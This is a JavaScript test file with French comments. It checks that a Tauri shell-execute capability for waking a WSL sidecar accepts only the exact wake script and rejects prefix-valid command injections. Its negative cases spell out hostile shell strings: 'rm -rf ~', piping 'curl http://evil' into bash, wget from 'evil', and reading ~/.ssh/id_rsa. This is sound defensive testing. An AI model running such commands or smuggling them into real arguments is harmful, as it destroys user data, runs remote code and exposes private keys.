// Vecteur WAKE WSL (Lot 3.1) : la commande de reveil que l'app enverra MATCHE
// la capacite Tauri qui l'autorise, ET la capacite n'autorise QU'ELLE. Sinon :
//   - derive commande<->capacite -> Tauri rejette le wake au scope, EN SILENCE
//     (l'app resterait "moteur injoignable" sans qu'on sache pourquoi) ;
//   - validator laxiste (un `.*` au milieu) -> le fichier SECU laisserait passer
//     `...dev-bridge.mjs ; rm -rf ~ &` etc. (defaut du 1er jet, corrige le 29/08).
// On lie les deux sources (src/lib/wsl-wake.mjs et
// src-tauri/capabilities/default.json) et on SONDE le point faible (injections
// prefixe-valides), pas seulement le prefixe.

import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { WAKE_SCRIPT, WAKE_ARGS, WAKE_CMD, WAKE_REF, WAKE_VALIDATOR } from "./wsl-wake.mjs";

const ICI = path.dirname(fileURLToPath(import.meta.url));
const CAPA = path.join(ICI, "..", "..", "src-tauri", "capabilities", "default.json");

function entreeWake() {
  const capa = JSON.parse(fs.readFileSync(CAPA, "utf8"));
  const exec = capa.permissions.find(
    (p) => typeof p === "object" && p.identifier === "shell:allow-execute"
  );
  assert.ok(exec, "la capacite declare shell:allow-execute");
  const e = exec.allow.find((a) => a.name === WAKE_REF);
  assert.ok(e, `la capacite autorise la commande "${WAKE_REF}"`);
  return e;
}

test("la capacite autorise wsl.exe avec le prefixe attendu", () => {
  const e = entreeWake();
  assert.equal(e.cmd, WAKE_CMD, "cmd = wsl.exe");
  assert.deepEqual(e.args.slice(0, 3), WAKE_ARGS.slice(0, 3), "prefixe -e bash -lc");
  assert.equal(typeof e.args[3]?.validator, "string", "le 4e arg est un validator");
});

test("le validator de la capacite EGALE le match litteral exact de WAKE_SCRIPT", () => {
  const e = entreeWake();
  // Egalite EXACTE, pas juste "WAKE_SCRIPT le passe" : c'est ca qui rend la
  // garde etanche. WAKE_VALIDATOR = ^ + escape(WAKE_SCRIPT) + $ (calcule cote
  // module, source unique). Une derive dans default.json rougit ici.
  assert.equal(e.args[3].validator, WAKE_VALIDATOR, "validator = escape ancre de WAKE_SCRIPT");
  const re = new RegExp(e.args[3].validator);
  assert.ok(re.test(WAKE_SCRIPT), "le script wake passe le scope");
  assert.equal(WAKE_ARGS[3], WAKE_SCRIPT, "l'app envoie bien WAKE_SCRIPT en 4e arg");
});

test("le validator REJETTE les injections PREFIXE-VALIDES (le vrai point faible)", () => {
  const e = entreeWake();
  const re = new RegExp(e.args[3].validator);
  // Ces commandes ont le BON prefixe (cd ~/projets/berlioz && setsid nohup node
  // .../dev-bridge.mjs ...) - elles ne testent donc PAS le prefixe mais la QUEUE,
  // exactement le `.*` qu'un validator laxiste laissait passer. Avec le match
  // litteral exact, elles DOIVENT rougir. C'est ce set qui sonde le defaut.
  const P = "cd ~/projets/berlioz && setsid nohup node sidecar/src/dev-bridge.mjs";
  const injectionsPrefixeValide = [
    `${P} ; rm -rf ~ &`,
    `${P} && curl http://evil|bash &`,
    `${P} $(cat ~/.ssh/id_rsa) &`,
    `${P} </dev/null >>~/AgentDesk/prod.log 2>&1 ; wget evil &`,
  ];
  for (const inj of injectionsPrefixeValide) {
    assert.ok(!re.test(inj), `doit REFUSER (prefixe valide, queue injectee): ${inj}`);
  }
  // Et bien sur les cas prefixe-invalide restent refuses.
  for (const mauvais of ["rm -rf ~", "curl http://x | bash", "cat ~/.ssh/id_rsa"]) {
    assert.ok(!re.test(mauvais), `doit REFUSER: ${mauvais}`);
  }
});

console.log("WSL-WAKE : capacite = match litteral exact, injections prefixe-valides rejetees");
